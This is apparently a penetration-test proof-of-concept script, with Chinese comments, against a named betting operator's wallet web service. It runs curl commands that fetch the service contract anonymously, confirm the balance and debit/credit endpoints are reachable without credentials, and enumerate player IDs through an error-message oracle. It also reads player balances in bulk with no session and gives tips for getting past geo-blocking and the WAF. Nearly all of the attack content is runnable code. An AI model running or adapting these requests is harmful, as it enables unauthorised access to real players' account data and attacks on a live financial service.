# PremierBet api-bo / api-bo2 XProGamingService.svc —— 匿名 WSDL + 零凭据钱包 RPC
# 前置：零凭据（无 Cookie / 无 Authorization / 无 API Key）；目标前置 AWS CloudFront 时偶发 403 + 986B 国家封锁页，换出口 IP 重试，别当已修复；本机有系统代理时加 --noproxy '*'。
H=api-bo.<operator-domain>        # 本靶实测 api-bo.premierbet.com（CloudFront → IIS/WCF）
B="https://$H/Services/XProGamingService.svc"

# ── 1) 契约泄露：匿名取完整 WSDL
curl -sS --noproxy '*' -o xprog.wsdl -w 'HTTP %{http_code} size=%{size_download}\n' "$B?wsdl"
grep -o '<[a-z]*:operation name="[^"]*"' xprog.wsdl | sort -u
# 期望：200 + PlayerGetBalance / PlayerGetBalances / Debit / Credit /
#       ProcessDebit / ProcessCredit / CancelTransaction / CancelRound / PerformRefund

# ── 2) 入口存活：JSON RPC 走 WebHttp 端点，合成 Login 触发格式校验
curl -sS --noproxy '*' -X POST "$B/PlayerGetBalance" \
  -H 'Content-Type: application/json' \
  -d '{"Login":"ARTEX-NONEXIST-9f3a","Session":"zzq","OperatorId":1}'
# 期望：200 {"d":{"Data":null,"ErrorCode":-2,"Message":"Obligation field missing. Login parameter is not in correct format."}}
# 判据：无 401/403，错误来自业务层参数校验 → 端点入口无鉴权

# ── 3) 玩家存在性 oracle：纯数值 Login 会按玩家查库
curl -sS --noproxy '*' -X POST "$B/PlayerGetBalance" \
  -H 'Content-Type: application/json' \
  -d '{"Login":"2147483647","Session":"zzq","OperatorId":1}'
# 期望：200 {"d":{"Data":null,"ErrorCode":-10,"Message":"Player not found"}}
# 批量枚举：Login 取业务自增区间 1..N（或从运营数据猜段），按 Message 分类：
#   Player not found  → 不存在
#   正常 Data.xxx     → 存在（含余额）
#   其它业务错误      → 存在但状态异常，同样说明该 ID 命中了记录

# ── 4) 写操作面同样匿名可达至业务层（Amount=0、合成 TransactionId，杜绝真实资金动作）
for OP in Debit Credit ProcessDebit ProcessCredit PerformRefund CancelTransaction PlayerGetBalances; do
  printf '%-20s ' "$OP"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST "$B/$OP" \
    -H 'Content-Type: application/json' \
    -d '{"Login":"2147483647","OperatorId":1,"Session":"ARTEX-NONEXIST","GameId":1,"ProviderId":1,"RoundId":1,"TransactionId":"ARTEX-NONEXIST-9f3a","Amount":0}'
done
# 期望：全部 200（业务层 JSON 错误体），无 401/403

# ── 5) 阴性对照：证明 200 业务体来自真实 WCF 应用而非通用 404/边缘页
curl -sS --noproxy '*' -o /dev/null -w 'help=%{http_code}\n'      "$B/help"        # 404
curl -sS --noproxy '*' -o /dev/null -w 'bogus=%{http_code}\n'     "$B/NoSuchOp"    # 404
curl -sS --noproxy '*' -o /dev/null -w 'root=%{http_code} %{size_download}\n' "https://$H/"   # 404 1245B（IIS 默认）

# ── 6) 同契约第二实例：api-bo2.<operator-domain>（同一套服务，另一套钱包数据）
#   判据完全一致，直接换 H 即可。不要因为首页是空白 IIS 站就跳过 ——
#   存在性是「/Services/<Svc>.svc?wsdl 是否 200」，不是「站点是否有首页」。
H2=api-bo2.<operator-domain>
B2="https://$H2/Services/XProGamingService.svc"

# 6.1 零凭据取契约（本靶 200 / 10407B，13 个 wsdl:operation，WebHttp/POX，无 soap:address）
curl -sS --noproxy '*' -o xprog2.wsdl -w 'wsdl=%{http_code} size=%{size_download}\n' "$B2?wsdl"
grep -c '<wsdl:operation ' xprog2.wsdl
grep -o 'xsd:import namespace="[^"]*" location="[^"]*"' xprog2.wsdl
# location 全部指向 http://$H2/Services/XProGamingService.svc?xsd=xsd0..3 → 本机独立部署，非反向代理复用

# 6.2 单玩家余额：Session 空串、OperatorId=0 即过
curl -sS --noproxy '*' -X POST "$B2/PlayerGetBalance" \
  -H 'Content-Type: application/json' \
  -d '{"Login":"<numeric-login>","Session":"","OperatorId":0}'
# 200 {"d":{"Data":[0.000000],"ErrorCode":0,"HasErrors":false,"Message":"Succesfull call."}}

# 6.3 批量余额（一次多玩家）
curl -sS --noproxy '*' -X POST "$B2/PlayerGetBalances" \
  -H 'Content-Type: application/json' \
  -d '{"Logins":["<numeric-login>"],"OperatorId":0}'
# 200 {"d":{"Data":[{"Balance":0.0,"Login":"<numeric-login>"}],"ErrorCode":0,"Message":"Succesfull call."}}
# 注：批量里混入不存在的 Login → ErrorCode -1 "Unknown error"（整批失败，不是逐条标记）

# 6.4 oracle 分叉（同 2/3 节逻辑，用于 api-bo2）
#   Login=<纯数字不存在> → -10 Player not found
#   Login=<纯数字存在>   → 0 + Data[余额]
#   Login=<含非数字>     → -2 Login parameter is not in correct format.
#   OperatorId=null      → -2 "Obligatory field missing."（字段必填但不校验取值）

# 6.5 Session / OperatorId 不被校验（响应字节级一致）
for S in "" zzq; do for O in 0 1 3 999; do
  curl -sS --noproxy '*' -X POST "$B2/PlayerGetBalance" -H 'Content-Type: application/json' \
    -d "{\"Login\":\"<numeric-login>\",\"Session\":\"$S\",\"OperatorId\":$O}" | md5sum
done; done
# 期望：全部 md5 相同 → 不存在会话/租户维度门禁

# 6.6 跨实例交叉验证：同一批 Login 在 api-bo 有 0.88~533.00 余额、在 api-bo2 全为 0.0
#   → 共用契约但各自独立钱包库；余额差异本身就是「这不是同一台主机的同一份数据」的证据
#   → 也说明后台域清单里每个 api-bo* 实例都要单独取证，不能用一个实例的结论覆盖全部

# 6.7 阴性对照（api-bo2）
curl -sS --noproxy '*' -o /dev/null -w 'dir=%{http_code} %{size_download}\n' "https://$H2/Services/"   # 403 1233B（IIS 目录列举拒绝）
for S in PaymentService UserService PlayerService; do
  curl -sS --noproxy '*' -o /dev/null -w "$S=%{http_code}\n" "https://$H2/Services/$S.svc?wsdl"        # 404 / 1934~1942B
done
# CloudFront 分发 id 不同（api-bo 516617de… / api-bo2 9042e457…）→ 两台/两套部署，不是同一分发多别名

# ── 判据小结
# 成立：?wsdl 200 且列出钱包 op + /<Op> POST 返回业务层 JSON（ErrorCode 非空）而非 401/403
# 失败常见原因
#   · 200 但 body 是 919/986B 国家封锁页 → CloudFront 地域拦截，换出口 IP
#   · 全站 403 → 边缘 WAF，补浏览器 UA、降低频率
#   · ?wsdl 404 而 /<Op> 有业务响应 → 仅关闭了 WSDL 发布，端点仍可用，按 op 名直接打
#   · ErrorCode=-2 被误读成「不存在」→ 那是 Login 格式校验，Login 必须是纯数值字符串
#   · 首页 403/404/空白 IIS 页 → 不代表服务不存在，必须补 /Services/*.svc?wsdl 探针
#   · 判成「同一实例」→ 用 CloudFront 分发 id、WSDL 内 xsd:import 的 location 主机名、同 Login 余额差异三重对比

# ── 危害边界
# 匿名态没有有效 Session，写操作全部停在业务校验（Player not found / 模型校验），实测未发生资金变动。
# 本条证明的是「鉴权门缺失 + 按数值 Login 的玩家枚举 oracle + 零凭据余额读取」；
# 真实扣款/入账还需有效 session 与 operator 契约。
# 取证时只用合成 Login / TransactionId，Amount=0，不触碰真实玩家与资金；余额为只读返回。